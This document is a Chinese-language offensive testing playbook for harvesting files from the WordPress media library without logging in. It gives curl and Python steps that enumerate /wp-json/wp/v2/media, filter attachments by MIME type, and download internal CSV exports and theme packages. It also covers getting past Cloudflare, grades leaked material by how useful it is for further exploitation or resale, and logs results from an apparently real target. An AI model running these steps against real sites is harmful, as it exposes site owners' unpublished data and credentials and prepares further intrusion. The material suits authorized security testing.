# WordPress 媒体库匿名暴露内部运维产物（wp/v2/media attachment 直链下载）

## 原理

WordPress 的 `attachment` 是 post_type，默认 `show_in_rest = true`，所以
`GET /wp-json/wp/v2/media` 对匿名用户开放，返回每条附件的完整 JSON，包含：

- `id` / `title.rendered` / `mime_type` / `date`
- `source_url` —— 文件直链，可直接下载
- `media_details` —— 尺寸、文件路径等

运维/运营把「CSV 导出、主题包、插件包、SQL dump、许可证文件」当普通附件上传后，
它们就成了匿名可读的 attachment。**目录 listing 关闭（/wp-content/uploads/ → 403）并不构成防护**，
因为文件名由 `source_url` 直接给出。

## 前置

- 目标是 WordPress，`/wp-json/` 可达
- 无需凭据、无需 Cookie、无需登录
- CDN/WAF 前置（Cloudflare 等）通常不拦普通 GET，带常规浏览器 UA 即可
- 本机若有系统代理，导致 5xx/超时/体积异常时优先 `--noproxy '*'` 直连复测

## 步骤

```bash
TARGET="https://<TARGET>"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 探测媒体库可用性 + 规模（看 x-wp-total / x-wp-totalpages 响应头）
curl -sk --noproxy '*' -A "$UA" -D - -o media_p1.json \
  "$TARGET/wp-json/wp/v2/media?per_page=100&page=1" | head -20
#  判据：HTTP 200 且响应头含 x-wp-total: <N>、x-wp-totalpages: <M>
#  401/404 → 站点关了 REST 或装了 REST 防护插件，本路走不通

# ② 按 mime_type 精确过滤，把上千条图片压缩成个位数结果（关键一步，别翻 19 页）
for mt in text/csv text/plain application/zip application/json application/octet-stream application/pdf; do
  echo "=== $mt ==="
  curl -sk --noproxy '*' -A "$UA" -D - \
    "$TARGET/wp-json/wp/v2/media?mime_type=$(printf %s "$mt" | sed 's#/#%2F#')&per_page=100" \
    -o "media_$(echo $mt | tr '/' '_').json" | grep -iE 'x-wp-total|^HTTP'
  python3 -c "
import json,sys
d=json.load(open('media_$(echo $mt | tr '/' '_').json'))
for a in d:
    print(a['id'], a['mime_type'], a['title']['rendered'][:50], a['source_url'])
" 2>/dev/null
  sleep 4
done

# ③ 直接下载，验证是真实文件而不是媒体记录残留
curl -sk --noproxy '*' -A "$UA" -o artifact.csv -D - \
  "$TARGET/wp-content/uploads/2026/03/permalink-backup.csv" | head -12
#  判据：200 + content-type: text/csv + content-length 与真实行数匹配
head -3 artifact.csv          # 看表头，确认是内部导出而非模板
wc -l artifact.csv

# ④ 大文件（主题包/插件包）先 HEAD 探体积，再按需下载
curl -skI --noproxy '*' -A "$UA" \
  "$TARGET/wp-content/uploads/2018/06/<theme>-2.9.10-xxxxxxxx.zip"
#  判据：200 + content-length 2.5–6MB + cf-cache-status: HIT（说明是 CDN 缓存里的真实静态文件）
```

## 判据（必须凑齐，缺一不可）

| 检查 | 期望 | 含义 |
|---|---|---|
| `GET /wp-json/wp/v2/media?per_page=100` | 200 + `x-wp-total: <N>` | 媒体库匿名可枚举 |
| `?mime_type=text/csv` | 200 + `x-wp-total` 很小 | 存在非图片业务文件 |
| `source_url` 直接 GET | 200 + 正确 content-type + 合理 content-length | 文件真实可下 |
| 正文抽样 | 含内部字段名/未发布数据 | 是运维产物，不是示例模板 |

## 阴性对照（必做，否则容易误判）

```bash
# 目录 listing 应当关闭 —— 泄露只限"已知文件名"，不是整目录遍历
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}\n' "$TARGET/wp-content/uploads/"
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}\n' "$TARGET/wp-content/uploads/2026/03/"
#  期望 403 "You don't have permission to access this resource"（Apache/2.4.x）

# 编辑上下文应当被拒 —— 证明拿到的只是公开字段
curl -sk --noproxy '*' -A "$UA" "$TARGET/wp-json/wp/v2/media?per_page=1&context=edit"
#  期望 401 {"code":"rest_forbidden_context"}
```

## 失败时的常见原因

1. `per_page` 上限：WordPress 硬上限 100，写成 200 直接 400 `rest_invalid_param`。
2. `mime_type` 写法：必须是 `text/csv`，写 `.csv` 或 `csv` 都过滤不到。
3. REST 被关：`rest_enabled=false`、WordPress 安全插件（Wordfence/iThemes/Perfmatters）会返回 401/404 —— 此时改走 `?p=<id>` 附件页、`/feed/`、`sitemap.xml` 找 `wp-content/uploads` 路径。
4. 媒体记录残留：attachment 记录还在但物理文件已被删除 → 直链 404，不构成泄露（本例 5 个 zip 里就有 1 个是 404）。
5. Cloudflare 挑战：普通 UA 被 challenge 时换 `--noproxy '*'` 直连源站 IP + `Host`，或放慢到 4s 以上间隔。
6. 体积异常小或 502：本机系统代理污染，加 `--noproxy '*'` 复测。

## 泄露物做价值分级（决定 severity）

- **有凭据/密钥/.env/.sql dump** → 直接升级到 high/critical，转利用链。
- **有内部业务映射**（商品 ID↔permalink、SKU、内部编码、未发布条目）→ medium/low，可作为后续 IDOR/枚举的字典。
- **有商业源码/主题包/插件包** → low，价值在源码审计 + 转售，可 grep 硬编码 key、鉴权逻辑、内网地址。
- **只有订单号/客户邮箱/手机号 PII** → 按数据量与地区法规定级，通常 high。

## 复现记录（本项目实测）

- `x-wp-total: 1862`、`x-wp-totalpages: 19`
- `mime_type=text/csv` → 1 条：`id=6971938`，`title=permalink-backup`，直链 `/wp-content/uploads/2026/03/permalink-backup.csv`（23030B，394 行）
  - 表头 `product_id,post_status,current_permalink,restored_permalink`
  - `post_status` 分布：publish 210 / **private 183** / trash 1 → 未发布商品的命名规律被打穿
- `mime_type=application` → 5 条全为 Flatsome 主题包 zip，4 个 HEAD 200（2.5–5.7MB，`cf-cache-status: HIT`），1 个 404 残留
  - 抽检解包 506 文件，`style.css` 头为 `Theme Name: Flatsome / Version: 2.9.10`
  - 未见 license / .env / 密钥 / .sql
- 阴性对照：`/wp-content/uploads/` → 403（Apache/2.4.6）；`context=edit` → 401 `rest_forbidden_context`

## 上游衔接

媒体库枚举本身属于「WordPress REST 未授权信息收割」的一部分（同库既有条目已覆盖用户枚举 + 全量页面/媒体拉取 + 版本指纹）；
本条是它的下游落点：**用 mime_type 把附件列表收敛成可下载文件清单，再逐个验真**。